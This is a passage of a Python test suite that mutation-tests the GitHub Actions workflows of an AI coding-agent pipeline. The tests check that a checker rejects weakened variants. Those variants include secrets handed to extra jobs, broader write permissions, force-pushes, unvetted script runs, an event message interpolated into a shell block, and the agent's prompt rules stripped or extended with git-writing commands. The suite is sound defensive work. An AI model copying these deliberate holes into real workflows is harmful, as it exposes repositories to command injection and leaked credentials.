        def briefs_from_api(wf):
            st = epic_step(wf, "snapshot")
            st["run"] = st["run"].replace('cp -R "$RUNNER_TEMP/epic/briefs" .agent/briefs', "true")

        def download_conditional(wf):
            next(s for s in job_steps(wf, "agent-epic")
                 if str(s.get("uses", "")).startswith("actions/download-artifact@"))["if"] = "false"

        self.cases(((a_worktree_step, "every lot builds in the checkout"),
                    (a_git_identity, "every lot builds in the checkout"),
                    (a_review_directory, "makes no .agent/review/ directory"),
                    (briefs_from_api, "route's plan and briefs"),
                    (download_conditional, "downloads route's plan, once")))

    def test_epic_prompt_mutants_are_rejected(self):
        def cut(text, new):
            def mutate(wf):
                st = epic_step(wf, "model")
                self.assertIn(text, st["with"]["prompt"])
                st["with"]["prompt"] = st["with"]["prompt"].replace(text, new)
            mutate.__name__ = text[:40]
            return mutate

        self.cases(((cut("After the last wave you finish the integration", "Then stop"),
                     "finishes the integration after the last wave"),
                    (cut("git diff --output=.agent/review-lot-<n>.diff <base> -- <the paths the lot owns>",
                         "the lot's files"), "hands each lot reviewer the lot's diff"),
                    (cut("The files listed in .github/agent-integrator-paths are yours, never a builder's",
                         "Anyone may edit any file"), "keeps the integrator paths its own"),
                    (cut("Run no git command that writes — no add, commit, stash, checkout, reset, "
                         "merge, branch or push", "Commit each lot"), "run no git command that writes"),
                    (cut("Run no git command that writes", "Run no git command that writes; first run "
                         "cd worktrees/lot-1 && git merge agent-epic, then"), "run no git command that writes"),
                    (cut("the lane adds which issues it closes and the lots it skipped",
                         "the lane adds a reference to every lot for a human to close"),
                     "says the lane writes which issues the pull request closes"),
                    (cut("When this lane grants you a build or a lint command, run it before you finish",
                         "Finish"), "asks for the build and the lint")))

    def test_epic_collect_mutants_are_rejected(self):
        def against_head(wf):
            st = collect(wf, "agent-epic")
            st["run"] = st["run"].replace('git diff --cached --binary "$BASE" > .agent/agent.patch',
                                          "git diff --cached --binary > .agent/agent.patch")

        def worktrees_excluded(wf):
            st = collect(wf, "agent-epic")
            st["run"] = st["run"].replace("git add -A -- . ':(exclude).agent'\n",
                                          "git add -A -- . ':(exclude).agent' ':(exclude)worktrees'\n")

        def worktrees_unstaged(wf):
            st = collect(wf, "agent-epic")
            st["run"] = st["run"].replace("git add -A -- . ':(exclude).agent'\n",
                                          "git add -A -- . ':(exclude).agent'\n"
                                          "git rm -r -q -f --cached --ignore-unmatch -- worktrees\n")

        def history_read(wf):
            st = collect(wf, "agent-epic")
            st["run"] = st["run"].replace('git diff --cached --binary "$BASE" > .agent/agent.patch',
                                          'git diff --cached --binary "$BASE" > .agent/agent.patch\n'
                                          'git log --format=%s "$BASE"..HEAD > .agent/lots.txt')

        def base_from_the_runner(wf):
            collect(wf, "agent-epic")["env"]["BASE"] = "${{ steps.snapshot.outputs.base }}"

        self.cases(((against_head, "diffs the staged checkout against the event's commit"),
                    (worktrees_excluded, "diffs the staged checkout against the event's commit"),
                    (worktrees_unstaged, "diffs the staged checkout against the event's commit"),
                    (history_read, "reads nothing off the history"),
                    (base_from_the_runner, "owes a RED run for exactly the lots")))

    def test_epic_collect_takes_the_one_checkout_beside_a_gitignored_worktrees(self):
        """The real epic Collect on a repository shaped like the job's: every
        lot wrote the one checkout and nothing was committed, and a gitignored
        worktrees/ sits in it — as on any runner or clone that made one. An
        exclude naming worktrees/ made `git add` refuse the whole stage (git
        2.50.1), which failed every such Collect; the change is taken, and
        nothing under worktrees/ or .agent/ is."""
        with tempfile.TemporaryDirectory() as tmp:
            env = self.git_fixture(tmp)
            t = Path(tmp)

            def git(*args):
                return subprocess.run(["git"] + list(args), cwd=tmp, env=env, check=True,
                                      capture_output=True, text=True).stdout.strip()

            (t / ".gitignore").write_text("worktrees/\n")
            git("add", ".gitignore")
            git("commit", "-qm", "ignore worktrees")
            base = git("rev-parse", "HEAD")
            (t / "worktrees/lot-12").mkdir(parents=True)
            (t / "worktrees/lot-12/stray.txt").write_text("not the change\n")
            (t / "src").mkdir()
            (t / "src/a.txt").write_text("lot twelve\n")
            (t / "src/b.txt").write_text("lot thirteen\n")
            (t / ".agent/briefs").mkdir(parents=True)
            (t / ".agent/pr-body.md").write_text("body\n")
            (t / ".agent/epic.md").write_text("the epic\n")
            (t / ".agent/plan.json").write_text("{}\n")
            (t / ".agent/briefs/12.md").write_text("brief\n")
            (t / ".agent/review-lot-12.diff").write_text("the lot's diff\n")
            (t / ".agent/red-run-12.txt").write_text("$ make test\nexit 1\n")
            env.update(BASE=base, RED_LOTS="12", MODEL_OUTCOME="success", FINISHED="true")
            result = run_bash(collect(BASE, "agent-epic")["run"], tmp, env)
            self.assertEqual(result.returncode, 0, result.stderr)
            patch_text = (t / ".agent/agent.patch").read_text()
            self.assertIn("lot twelve", patch_text)
            self.assertIn("lot thirteen", patch_text)
            self.assertNotIn("worktrees/", patch_text)
            self.assertNotIn(".agent/", patch_text)
            self.assertEqual(git("rev-parse", "HEAD"), base)
            for gone in ("epic.md", "briefs", "plan.json"):
                self.assertFalse((t / ".agent" / gone).exists(), gone)
            # The reviewers' evidence rides in the artefact.
            self.assertTrue((t / ".agent/review-lot-12.diff").exists())
            self.assertFalse((t / ".agent/lots.txt").exists())

    def test_epic_prompts_without_the_claim_rule_are_rejected(self):
        """The orchestrator makes a builder's out-of-lot edit and claims it; the
        builder only reports the need. Either losing the rule, or its limit,
        fails the suite."""
        def model(w):
            return next(s for s in w["jobs"]["agent-epic"]["steps"]
                        if "claude-code-action" in s.get("uses", ""))["with"]

        for cut in ("you make that edit once its wave has returned",
                    "append one line per such file to .agent/claims.txt",
                    "Never claim a file another lot owns, built or skipped, or a registry file",
                    "never counts it as the lot having landed"):
            with self.subTest(cut=cut):
                workflow = copy.deepcopy(BASE)
                w = model(workflow)
                flat = " ".join(w["prompt"].split())
                self.assertIn(cut, flat)
                w["prompt"] = flat.replace(cut, "do as you see fit", 1)
                self.assert_fails_with(workflow, "the orchestrator makes a builder's out-of-lot edit itself")
        for cut in ("do not write it", "and the caller makes it and claims it for your lot",
                    "Never ask this for a file another lot owns or a registry file"):
            with self.subTest(cut=cut):
                workflow = copy.deepcopy(BASE)
                w = model(workflow)
                self.assertIn(cut, w["claude_args"])
                w["claude_args"] = w["claude_args"].replace(cut, "do as you see fit", 1)
                self.assert_fails_with(workflow, "the lot builder never writes a file outside its Owns")

    def test_the_claim_deny_list_handed_to_the_model_is_rejected(self):
        for added in ('cp "$RUNNER_TEMP/epic/claims-deny.json" .agent/claims-deny.json',
                      'cp -R "$RUNNER_TEMP/epic/." .agent/route'):
            with self.subTest(added=added):
                workflow = copy.deepcopy(BASE)
                st = step(workflow, "agent-epic", "snapshot")
                st["run"] = st["run"] + added + "\n"
                self.assert_fails_with(workflow, "the claim deny-list never reaches the model")
        workflow = copy.deepcopy(BASE)
        model = step(workflow, "agent-epic", "model")
        model["with"]["prompt"] += " Read $RUNNER_TEMP/epic/claims-deny.json too."
        self.assert_fails_with(workflow, "the claim deny-list never reaches the model")

    def test_the_claim_deny_list_left_on_the_implementer_runner_is_rejected(self):
        workflow = copy.deepcopy(BASE)
        st = step(workflow, "agent-epic", "snapshot")
        st["run"] = st["run"].replace('rm -f "$RUNNER_TEMP/epic/claims-deny.json"\n', "", 1)
        self.assertNotEqual(workflow, BASE)
        self.assert_fails_with(workflow, "deletes the claim deny-list from its runner before the model")

    def test_lots_job_weakened_is_rejected(self):
        def token_job_wide(w):
            w["jobs"]["lots"]["env"] = {"GH_TOKEN": "${{ secrets.GITHUB_TOKEN }}"}

        def another_secret(w):
            step(w, "lots", "check")["env"]["X_TOKEN"] = "${{ secrets.AGENT_PAT }}"

        def ignorable(w):
            step(w, "lots", "check")["continue-on-error"] = True

        def extra_run(w):
            job_steps(w, "lots").insert(1, {"name": "x", "run": "bash .agent/setup.sh"})

        def writes(w):
            w["jobs"]["lots"]["permissions"]["contents"] = "write"

        def issues_write(w):
            w["jobs"]["lots"]["permissions"]["issues"] = "write"

        def prs_write(w):
            w["jobs"]["lots"]["permissions"]["pull-requests"] = "write"

        # A merged pull request listed in the epic's Tasks reads as unreadable
        # without it, and the epic never closes by a merge.
        def no_prs(w):
            del w["jobs"]["lots"]["permissions"]["pull-requests"]

        def outcome_unheard(w):
            del step(w, "lots", "check")["env"]["MODEL_OUTCOME"]

        def finished_unheard(w):
            del step(w, "lots", "check")["env"]["FINISHED"]

        def outcome_from_a_file(w):
            step(w, "lots", "check")["env"]["FINISHED"] = "${{ needs.agent-epic.outputs.collect_problem }}"

        def a_status_file(w):
            js = job_steps(w, "lots")
            js.insert(js.index(step(w, "lots", "check")), {
                "id": "trusted", "env": {"LOTS": "${{ needs.route.outputs.lots }}"},
                "run": 'for n in $LOTS; do printf \'%s unverified\\n\' "$n" >> "$RUNNER_TEMP/lots-in/lots.txt"; done\n'})

        def an_unverified_status(w):
            js = job_steps(w, "lots")
            js.insert(js.index(step(w, "lots", "check")), {
                "id": "status", "run": 'echo "status=unverified" >> "$GITHUB_OUTPUT"\n'})

        def the_event_checkout(w):
            del job_steps(w, "lots")[0]["with"]["ref"]

        def the_implementers_patch(w):
            next(s for s in job_steps(w, "lots") if (s.get("with") or {}).get("path") == "${{ runner.temp }}/agent")[
                "with"]["name"] = "agent-patch"

        def before_the_synthesis(w):
            w["jobs"]["lots"]["if"] = w["jobs"]["lots"]["if"].replace(" && needs.synthesis.result == 'success'", "")

        def past_a_failed_build(w):
            w["jobs"]["lots"]["if"] = w["jobs"]["lots"]["if"].replace(" && needs.agent-epic.result == 'success'", "")

        self.cases(((token_job_wide, "job `lots` references no secret but its own read token"),
                    (another_secret, "job `lots` references no secret but its own read token"),
                    (ignorable, "runs the tested script and nothing else, unconditionally"),
                    (extra_run, "runs the tested script and nothing else, unconditionally"),
                    (writes, "job `lots` holds exactly contents: read, issues: read and pull-requests: read"),
                    (issues_write, "job `lots` holds exactly contents: read, issues: read and pull-requests: read"),
                    (prs_write, "job `lots` holds exactly contents: read, issues: read and pull-requests: read"),
                    (no_prs, "job `lots` holds exactly contents: read, issues: read and pull-requests: read"),
                    (outcome_unheard, "runs the tested script and nothing else, unconditionally"),
                    (finished_unheard, "runs the tested script and nothing else, unconditionally"),
                    (outcome_from_a_file, "runs the tested script and nothing else, unconditionally"),
                    (a_status_file, "no step writes or reads a lot status file"),
                    (an_unverified_status, "no step writes or reads a lot status file"),
                    (the_event_checkout, "the checkout in `lots` is the parent the synthesis decided"),
                    (the_implementers_patch, "job `lots` downloads both artefacts to exactly their paths"),
                    (before_the_synthesis, "job `lots` runs after route, the epic implementer and the synthesis"),
                    (past_a_failed_build, "job `lots` runs after route, the epic implementer and the synthesis")))

    def test_lots_refuses_an_unowned_path_whatever_the_model_outcome(self):
        """The real `lots` step on the raw artefact: a path no built lot owns
        refuses the run, its reason on `problem`, after a model step that
        failed exactly as after one that finished — salvage closes nothing,
        and it opens no way round ownership. An owned path passes."""
        check = step(BASE, "lots", "check")
        for outcome in ("failure", "success"):
            for path, refused in (("stray/new.txt", True), ("owned/new.txt", False)):
                with self.subTest(outcome=outcome, path=path), tempfile.TemporaryDirectory() as tmp:
                    t = Path(tmp)
                    (t / "epic").mkdir()
                    (t / "agent").mkdir()
                    (t / "epic/plan.json").write_text(json.dumps(
                        {"epic": 1, "lots": [{"issue": 10, "owns": ["owned/"]}], "skipped": []}))
                    (t / "agent/agent.patch").write_text(
                        "diff --git a/%s b/%s\nnew file mode 100644\n--- /dev/null\n+++ b/%s\n"
                        "@@ -0,0 +1 @@\n+x\n" % (path, path, path))
                    (t / "agent/pr-body.md").write_text("Body. Closes #10.\n")
                    # GH_REPO malformed: the one branch that would read GitHub
                    # (whether the epic closes) answers without the network.
                    env = {"PATH": tool_path("git", "python3"), "RUNNER_TEMP": tmp,
                           "GITHUB_OUTPUT": str(t / "out"), "GITHUB_STEP_SUMMARY": str(t / "summary"),
                           "HOME": tmp, "GH_TOKEN": "", "GH_REPO": "not a repository",
                           "FINISHED": "true" if outcome == "success" else "false",
                           "MODEL_OUTCOME": outcome, "STOP_REASON": ""}
                    # Its own repository: `lots` applies the patch to a throwaway
                    # index, and git writes that index's blobs into the object
                    # store of whatever checkout it runs in — never this one's.
                    repo = t / "repo"
                    (repo / ".github").mkdir(parents=True)
                    for name in ("agent-plan-epic", "agent-neutralise", "agent-issue-brief", "agent-integrator-paths"):
                        shutil.copy2(ROOT / ".github" / name, repo / ".github" / name)
                    for args in (["init", "-q"], ["add", "-A"],
                                 ["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "base"]):
                        subprocess.run(["git", *args], cwd=repo, check=True, env={**env, "PATH": env["PATH"]},
                                       capture_output=True)
                    result = run_bash(check["run"], repo, env)
                    if refused:
                        self.assertNotEqual(result.returncode, 0)
                        self.assertIn("problem=the patch writes a path that no lot built in this run owns",
                                      (t / "out").read_text())
                        self.assertFalse((t / "lots/pr-body.md").exists())
                    else:
                        self.assertEqual(result.returncode, 0, result.stderr)
                        body = (t / "lots/pr-body.md").read_text()
                        self.assertEqual("Closes #10" in body.splitlines(), outcome == "success", body)


def evaluate_files(overrides):
    """The real checker, with whole files replaced by in-memory text."""
    def read_text(path, *args, **kwargs):
        return overrides[Path(path)] if Path(path) in overrides else READ_TEXT(path, *args, **kwargs)

    output = io.StringIO()
    with patch.object(Path, "read_text", read_text), \
            patch.object(sys, "argv", [str(SUITE), str(ROOT)]), \
            contextlib.redirect_stdout(output):
        try:
            exec(CHECKER, {"__name__": "__main__"})
        except SystemExit as exc:
            return exc.code, output.getvalue()
    raise AssertionError("checker did not report a verdict")


def evaluate_with_workflow(name, text):
    """The real checker, with one more workflow of the project's own beside the
    checked-in ones: listed by the directory glob, read as `text`."""
    extra = ROOT / ".github/workflows" / name
    real_glob = Path.glob

    def glob(self, pattern, *args, **kwargs):
        found = list(real_glob(self, pattern, *args, **kwargs))
        if self == extra.parent and fnmatch.fnmatch(name, pattern):
            found = sorted(found + [extra])
        return iter(found)

    real_open = open

    def opened(path, *args, **kwargs):  # the action-pin check reads files with open()
        return io.StringIO(text) if Path(path) == extra else real_open(path, *args, **kwargs)

    with patch.object(Path, "glob", glob), patch("builtins.open", opened):
        return evaluate_files({extra: text})


class Resync(unittest.TestCase):
    """agent-resync.yml: each pin with a mutant that must lose it, and the
    checked-in merge and conflict steps run against a scratch repository and a
    fake gh — git and gh being all they run."""

    BASE_DOC = yaml.safe_load(RESYNC.read_text())

    def assert_resync_fails_with(self, mutate, substring, path=RESYNC, base=None):
        base = self.BASE_DOC if base is None else base
        doc = copy.deepcopy(base)
        mutate(doc)
        self.assertNotEqual(doc, base, "the mutant changed nothing")
        status, output = evaluate_files({path: yaml.safe_dump(doc)})
        failures = [line for line in output.splitlines() if "FAIL" in line]
        self.assertNotEqual(status, 0, output)
        self.assertTrue(any(substring in line for line in failures),
                        "no FAIL line contains %r:\n%s" % (substring, "\n".join(failures)))

    def test_current_resync_remains_allowed(self):
        status, output = evaluate_files({RESYNC: RESYNC.read_text()})
        self.assertEqual(status, 0, "\n".join(ln for ln in output.splitlines() if "FAIL" in ln))

    def test_resync_weakened_is_rejected(self):
        def run_of(doc, job="resync"):
            return doc["jobs"][job]["steps"][-1]

        def token(doc):
            return doc["jobs"]["resync"]["steps"][1]

        def on(doc):
            return doc.pop(True, None) or doc.pop("on")

        def npm(doc):
            run_of(doc)["run"] = "npm ci\n" + run_of(doc)["run"]

        def bash(doc):
            run_of(doc)["run"] += "bash ./scripts/after-merge.sh\n"

        def forced(doc):
            run_of(doc)["run"] = run_of(doc)["run"].replace("git push origin", "git push --force origin", 1)

        def worktree_merge(doc):
            run_of(doc)["run"] = run_of(doc)["run"].replace(
                'git merge-tree --write-tree "$head" "$MAIN"', 'git merge --no-edit "$MAIN"', 1)

        def checkout(doc):
            run_of(doc)["run"] = 'git checkout "$branch"\n' + run_of(doc)["run"]

        def job_token_writes(doc):
            doc["jobs"]["resync"]["permissions"]["contents"] = "write"

        def model_key(doc):
            run_of(doc)["env"]["ANTHROPIC_API_KEY"] = "${{ secrets.ANTHROPIC_API_KEY }}"

        def forks(doc):
            run_of(doc)["run"] = run_of(doc)["run"].replace("select(.isCrossRepository == false) | ", "", 1)

        def unbounded(doc):
            run_of(doc)["run"] = run_of(doc)["run"].replace('[ "$i" -ge 10 ]', '[ "$i" -ge 1000 ]', 1)

        def any_base(doc):
            run_of(doc)["run"] = run_of(doc)["run"].replace('--base "$BASE" ', "", 1)

        def main_hardcoded(doc):
            run_of(doc)["run"] = run_of(doc)["run"].replace("env.BASE", '"main"', 1)

        def base_from_elsewhere(doc):
            run_of(doc)["env"]["BASE"] = "main"

        def base_from_the_event(doc):
            run_of(doc)["env"]["BASE"] = "${{ github.event.repository.default_branch }}"

        def conflicts_base_from_the_event(doc):
            run_of(doc, "conflicts")["env"]["BASE"] = "${{ github.event.repository.default_branch }}"

        def empty_base_accepted(doc):
            run_of(doc)["run"] = run_of(doc)["run"].replace(' || [ -z "$BASE" ]', "", 1)

        def unread_base_runs_on(doc):
            run_of(doc, "conflicts")["run"] = run_of(doc, "conflicts")["run"].replace("  exit 1\n", "  true\n", 1)

        def push_to_any_branch(doc):
            doc["jobs"]["resync"]["if"] = doc["jobs"]["resync"]["if"].replace(
                "github.event_name == 'push' && github.ref == format('refs/heads/{0}', "
                "github.event.repository.default_branch)", "github.event_name == 'push'", 1)

        def fork_gate_runs(doc):
            doc["jobs"]["resync"]["if"] = doc["jobs"]["resync"]["if"].replace(
                "&& github.event.workflow_run.head_repository.full_name == github.repository ", "", 1)

        def any_branch_gate_runs(doc):
            doc["jobs"]["resync"]["if"] = doc["jobs"]["resync"]["if"].replace(
                "&& startsWith(github.event.workflow_run.head_branch, 'agent/issue-')", "", 1)

        def any_event(doc):
            doc["jobs"]["resync"]["if"] = doc["jobs"]["resync"]["if"].replace(
                " || github.event_name == 'schedule'", " || github.event_name != ''", 1)

        def no_retry(doc):
            o = on(doc)
            del o["workflow_run"]
            doc["on"] = o

        def no_schedule(doc):
            o = on(doc)
            del o["schedule"]
            doc["on"] = o

        def any_branch_finishing(doc):
            o = on(doc)
            del o["workflow_run"]["branches"]
            doc["on"] = o

        def other_workflow_run(doc):
            o = on(doc)
            o["workflow_run"]["workflows"] = ["CI"]
            doc["on"] = o

        def dispatch(doc):
            doc["on"] = dict(on(doc), workflow_dispatch={})

        def prt(doc):
            doc["on"] = dict(on(doc), pull_request_target={})

        def skipped_runs_share_the_group(doc):
            doc["concurrency"]["group"] = "agent-resync"

        def guard_removed(doc):
            run_of(doc)["run"] = run_of(doc)["run"].replace(
                'if ! git diff --quiet "$MAIN" "$tree" -- .github/; then', "if false; then", 1)

        def guard_on_workflows_only(doc):
            run_of(doc)["run"] = run_of(doc)["run"].replace(
                '"$tree" -- .github/; then', '"$tree" -- .github/workflows; then', 1)

        def guard_against_the_head(doc):
            run_of(doc)["run"] = run_of(doc)["run"].replace(
                'git diff --quiet "$MAIN" "$tree"', 'git diff --quiet "$head" "$tree"', 1)

        def guard_after_the_commit(doc):
            r = run_of(doc)["run"]
            guard = ('  if ! git diff --quiet "$MAIN" "$tree" -- .github/; then\n'
                     '    echo "#$pr: the merge\'s .github/ would differ from $BASE\'s; nothing is pushed"\n'
                     '    github="$github $pr:$head"\n    continue\n  fi\n')
            self.assertIn(guard, r)
            r = r.replace(guard, "", 1)
            at = r.index("  # Never forced:")
            run_of(doc)["run"] = r[:at] + guard + r[at:]

        def unchecked_name(doc):
            run_of(doc)["run"] = run_of(doc)["run"].replace(
                ' || ! [[ "$branch" =~ ^agent/issue-[0-9]+-[0-9]+$ ]]', "", 1)

        def every_push(doc):
            run_of(doc, "conflicts")["run"] = run_of(doc, "conflicts")["run"].replace(
                'if [ -n "$seen" ]; then', "if false; then", 1)

        def interpolated(doc):
            run_of(doc)["run"] = 'echo "${{ github.event.head_commit.message }}"\n' + run_of(doc)["run"]

        def open_top(doc):
            del doc["permissions"]

        def cancels(doc):
            doc["concurrency"]["cancel-in-progress"] = True

        def other_identity(doc):
            run_of(doc)["env"]["GIT_AUTHOR_NAME"] = "someone"

        def matrix(doc):
            doc["jobs"]["resync"]["strategy"] = {"matrix": {"b": ["x"]}}

        def restarts_running_gate(doc):
            run_of(doc)["run"] = run_of(doc)["run"].replace('if [ "$running" != "0" ]; then', "if false; then", 1)

        def any_head_running(doc):
            run_of(doc)["run"] = run_of(doc)["run"].replace('select(.headSha == \\"$head\\" and ', "select(", 1)

        def dispatched_only(doc):
            run_of(doc)["run"] = run_of(doc)["run"].replace(
                "--workflow gate.yml --branch", "--workflow gate.yml --event workflow_dispatch --branch", 1)

        def another_workflow(doc):
            run_of(doc)["run"] = run_of(doc)["run"].replace("--workflow gate.yml", "--workflow pr-checks.yml", 1)

        def unread_is_none(doc):
            run_of(doc)["run"] = run_of(doc)["run"].replace(
                'could not be read; nothing is pushed" >&2\n    failed=1\n    continue\n',
                'could not be read; nothing is pushed" >&2\n    running=0\n', 1)

        def dispatches(doc):
            run_of(doc)["run"] += 'gh workflow run gate.yml --ref "$branch"\n'

        def no_actions_read(doc):
            del doc["jobs"]["resync"]["permissions"]["actions"]

        def statuses_read(doc):
            doc["jobs"]["resync"]["permissions"]["statuses"] = "read"

        def actions_write(doc):
            doc["jobs"]["resync"]["permissions"]["actions"] = "write"

        def persisted(doc):
            doc["jobs"]["resync"]["steps"][0]["with"]["persist-credentials"] = True

        def push_on_job_token(doc):
            env = run_of(doc)["env"]
            env["GIT_CONFIG_KEY_0"] = env["GIT_CONFIG_KEY_0"].replace(
                "steps.app-token.outputs.token", "secrets.GITHUB_TOKEN")

        def push_without_auth(doc):
            for k in ("GIT_CONFIG_COUNT", "GIT_CONFIG_KEY_0", "GIT_CONFIG_VALUE_0"):
                del run_of(doc)["env"][k]

        def lists_on_app_token(doc):
            run_of(doc)["env"]["GH_TOKEN"] = "${{ steps.app-token.outputs.token }}"

        def owner(doc):
            token(doc)["with"]["owner"] = "some-org"

        def repositories(doc):
            token(doc)["with"]["repositories"] = "this,other"

        def kept_after_the_job(doc):
            token(doc)["with"]["skip-token-revoke"] = "true"

        def pull_requests_too(doc):
            token(doc)["with"]["permission-pull-requests"] = "write"

        def no_workflows(doc):
            del token(doc)["with"]["permission-workflows"]

        def other_action(doc):
            token(doc)["uses"] = "tibdex/github-app-token@" + "0" * 40

        def falls_back(doc):
            token(doc)["continue-on-error"] = True

        def secret_in_merge(doc):
            run_of(doc)["env"]["X"] = "${{ secrets.AGENT_APP_PRIVATE_KEY }}"

        def secret_in_conflicts(doc):
            run_of(doc, "conflicts")["env"]["X"] = "${{ secrets.AGENT_APP_PRIVATE_KEY }}"

        def token_in_conflicts(doc):
            run_of(doc, "conflicts")["env"]["GH_TOKEN"] = "${{ needs.resync.outputs.token }}"
            doc["jobs"]["resync"]["outputs"]["token"] = "${{ steps.app-token.outputs.token }}"

        def no_environment(doc):
            del doc["jobs"]["resync"]["environment"]

        def environment_on_conflicts(doc):
            doc["jobs"]["conflicts"]["environment"] = "agent-lane"

        cases = ((npm, "runs only git, gh and the shell's own words"),
                 (bash, "runs only git, gh and the shell's own words"),
                 (forced, "pushes once, by name, never forced"),
                 (worktree_merge, "runs git only to merge from objects and push"),
                 (checkout, "runs git only to merge from objects and push"),
                 (job_token_writes, "resync job `resync` holds exactly"),
                 (job_token_writes, "no job's own token writes contents in any workflow"),
                 (model_key, "references no secret but the job token and the App's"),
                 (forks, "from this repository, on a lane branch it re-reads"),
                 (unbounded, "takes at most ten open pull requests"),
                 (any_base, "open pull requests into the default branch"),
                 (main_hardcoded, "names no branch `main`"),
                 (base_from_elsewhere, "reads the default branch from the repository before anything names it"),
                 (base_from_the_event, "reads the default branch from the repository before anything names it"),
                 (conflicts_base_from_the_event, "job `conflicts` reads the default branch from the repository"),
                 (empty_base_accepted, "refuses an empty or unreadable answer"),
                 (unread_base_runs_on, "job `conflicts` reads the default branch from the repository"),
                 (push_to_any_branch, "runs on a push to the default branch, on a finished gate run"),
                 (fork_gate_runs, "never a fork's"),
                 (any_branch_gate_runs, "never a fork's"),
                 (any_event, "or on its schedule"),
                 (no_retry, "and on nothing else: no dispatch"),
                 (no_schedule, "and on nothing else: no dispatch"),
                 (any_branch_finishing, "and on nothing else: no dispatch"),
                 (other_workflow_run, "and on nothing else: no dispatch"),
                 (dispatch, "and on nothing else: no dispatch"),
                 (prt, "and on nothing else: no dispatch"),
                 (skipped_runs_share_the_group, "a queued run replaced and never a running one cancelled"),
                 (guard_removed, "pushes no merge whose .github/ differs from the default branch's"),
                 (guard_on_workflows_only, "pushes no merge whose .github/ differs from the default branch's"),
                 (guard_against_the_head, "pushes no merge whose .github/ differs from the default branch's"),
                 (guard_after_the_commit, "pushes no merge whose .github/ differs from the default branch's"),
                 (unchecked_name, "on a lane branch it re-reads"),
                 (every_push, "comments once per head and kind"),
                 (interpolated, "interpolates nothing into a `run:` block"),
                 (open_top, "declares `permissions: {}` at the top"),
                 (cancels, "a queued run replaced and never a running one cancelled"),
                 (other_identity, "commits as publish's bot identity"),
                 (matrix, "no matrix"),
                 (restarts_running_gate, "merges no branch whose gate is still running"),
                 (any_head_running, "merges no branch whose gate is still running"),
                 (dispatched_only, "merges no branch whose gate is still running"),
                 (another_workflow, "merges no branch whose gate is still running"),
                 (unread_is_none, "pushes nothing when it cannot tell"),
                 (dispatches, "resync job `resync` calls gh for exactly"),
                 (no_actions_read, "resync job `resync` holds exactly"),
                 (statuses_read, "resync job `resync` holds exactly"),
                 (actions_write, "the actions scope is read by verify-ci and the resync"),
                 (persisted, "and persists no credential"),
                 (push_on_job_token, "fetches and pushes with the App token"),
                 (push_without_auth, "fetches and pushes with the App token"),
                 (lists_on_app_token, "fetches and pushes with the App token"),
                 (owner, "mints the App token by publish's pinned action, for this repository"),
                 (repositories, "mints the App token by publish's pinned action, for this repository"),
                 (kept_after_the_job, "mints the App token by publish's pinned action, for this repository"),
                 (pull_requests_too, "mints the App token by publish's pinned action, for this repository"),
                 (no_workflows, "mints the App token by publish's pinned action, for this repository"),
                 (other_action, "mints the App token by publish's pinned action, for this repository"),
                 (falls_back, "mints the App token by publish's pinned action, for this repository"),
                 (secret_in_merge, "job `resync` names the App secrets in its token step alone"),
                 (secret_in_conflicts, "resync job `conflicts` holds no App secret and no App token"),
                 (token_in_conflicts, "job `resync` hands the App token to no other job"),
                 (no_environment, "resync's job `resync` runs in the default-branch-only `agent-lane` environment"),
                 (environment_on_conflicts, "resync's job `conflicts` names no environment"))
        for mutate, expect in cases:
            with self.subTest(mutation=mutate.__name__, expect=expect):
                self.assert_resync_fails_with(mutate, expect)

    def test_an_unconfigured_or_idle_resync_requests_no_environment_weakened_is_rejected(self):
        def lanes_unconditional(doc):
            doc["jobs"]["lanes"]["if"] = doc["jobs"]["lanes"]["if"].replace(
                " && vars.AGENT_APP_CLIENT_ID != ''", "", 1)

        def resync_unconditional(doc):
            doc["jobs"]["resync"]["if"] = doc["jobs"]["resync"]["if"].replace(
                " && vars.AGENT_APP_CLIENT_ID != ''", "", 1)

        def mints_idle(doc):
            doc["jobs"]["resync"]["if"] = doc["jobs"]["resync"]["if"].replace(
                " && needs.lanes.outputs.found != '0'", "", 1)

        def needs_nothing(doc):
            del doc["jobs"]["resync"]["needs"]

        def lanes_in_environment(doc):
            doc["jobs"]["lanes"]["environment"] = "agent-lane"

        def lanes_counts_forks(doc):
            st = doc["jobs"]["lanes"]["steps"][-1]
            st["run"] = st["run"].replace("select(.isCrossRepository == false) | ", "", 1)

        def lanes_hands_over_a_list(doc):
            doc["jobs"]["lanes"]["outputs"]["prs"] = "${{ steps.list.outputs.prs }}"

        def lanes_checks_out(doc):
            doc["jobs"]["lanes"]["steps"].insert(0, copy.deepcopy(doc["jobs"]["resync"]["steps"][0]))

        def client_id_on_conflicts(doc):
            doc["jobs"]["conflicts"]["if"] = doc["jobs"]["conflicts"]["if"].replace(
                "!cancelled() && ", "!cancelled() && vars.AGENT_APP_CLIENT_ID != '' && ", 1)

        cases = ((lanes_unconditional, "job `lanes` is skipped in a clone whose App is not configured"),
                 (resync_unconditional, "job `resync` is skipped in a clone whose App is not configured"),
                 (mints_idle, "job `resync` mints no token when `lanes` counted no lane pull request"),
                 (needs_nothing, "resync job `resync` needs ['lanes']"),
                 (lanes_in_environment, "resync's job `lanes` names no environment"),
                 (lanes_counts_forks, "job `lanes` counts the open lane pull requests by resync's own filter"),
                 (lanes_hands_over_a_list, "hands over only a number"),
                 (lanes_checks_out, "resync job `lanes` checks nothing out and runs no action"),
                 (client_id_on_conflicts, "the App's client ID variable is read by"))
        for mutate, expect in cases:
            with self.subTest(mutation=mutate.__name__, expect=expect):
                self.assert_resync_fails_with(mutate, expect)

    @staticmethod
    def job_runs(condition, ctx):
        """A job `if` evaluated over `ctx` (dotted names to values) — only the
        operators the resync's two `if`s use, which is all this is for."""
        expr = condition.strip()
        expr = expr[3:-2] if expr.startswith("${{") else expr
        expr = re.sub(r"\b(github|vars|needs)(\.[A-Za-z_][A-Za-z0-9_-]*)+",
                      lambda m: repr(ctx.get(m.group(0), "")), expr)
        expr = expr.replace("&&", " and ").replace("||", " or ")
        funcs = {"format": lambda f, *a: f.replace("{0}", a[0]) if a else f,
                 "startsWith": lambda a, b: a.lower().startswith(b.lower())}
        return bool(eval(expr, {"__builtins__": {}}, funcs))

    def resync_jobs_run(self, ctx):
        """(lanes, resync) as GitHub would decide them: a job whose need was
        skipped is skipped, whatever its own `if` says."""
        jobs = self.BASE_DOC["jobs"]
        lanes = self.job_runs(jobs["lanes"]["if"], ctx)
        return lanes, lanes and self.job_runs(jobs["resync"]["if"], ctx)

    SCHEDULE = {"github.event_name": "schedule", "github.repository": "o/r"}
    PUSH_MAIN = {"github.event_name": "push", "github.ref": "refs/heads/main",
